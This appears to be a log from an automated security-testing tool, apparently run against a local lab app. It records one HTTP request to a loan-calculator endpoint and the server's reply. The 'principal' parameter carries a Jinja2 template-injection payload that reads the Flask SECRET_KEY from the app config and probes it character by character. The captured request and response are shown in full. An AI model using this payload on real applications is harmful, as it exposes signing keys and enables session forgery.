# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: secret_key_char_class_deep_pro
- **Call ID**: 3JDHX7QBo0Bmwsff6YINmxckzaY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'None'%}{%print(1)%}{%endif%}{%if 'b' in v%}{%print(2)%}{%endif%}{%if 'e' in v%}{%print(3)%}{%endif%}{%if 'n' in v%}{%print(4)%}{%endif%}{%if 'N' in v%}{%print(5)%}{%endif%}{%if '1' in v%}{%print(6)%}{%endif%}{%if '2' in v%}{%print(7)%}{%endif%}{%if '3' in v%}{%print(8)%}{%endif%}{%if '4' in v%}{%print(9)%}{%endif%}{%if '5' in v%}{%print(0)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1147 bytes):
GET /total_loan_payments?principal=%7B%25set+k%3D%27SECRET%27+~+%28%27%25c%27+%25+95%29+~+%27KEY%27%25%7D%7B%25set+v+%3D+%28%27%25%28%27+~+k+~+%27%29s%27%29+%25+config%25%7D%7B%25if+v+%3D%3D+%27None%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27b%27+in+v%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27e%27+in+v%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%27n%27+in+v%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27N%27+in+v%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%271%27+in+v%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%272%27+in+v%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%273%27+in+v%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+%274%27+in+v%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25if+%275%27+in+v%25%7D%7B%25print%280%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 191ns, connect: 227.451µs, server: 9.160992ms, total: 9.942708ms
[info] response: HTTP/1.1 200 OK (body size: 134)
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-9822898.txt
[info] response packet (377 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:52:36 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "349" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
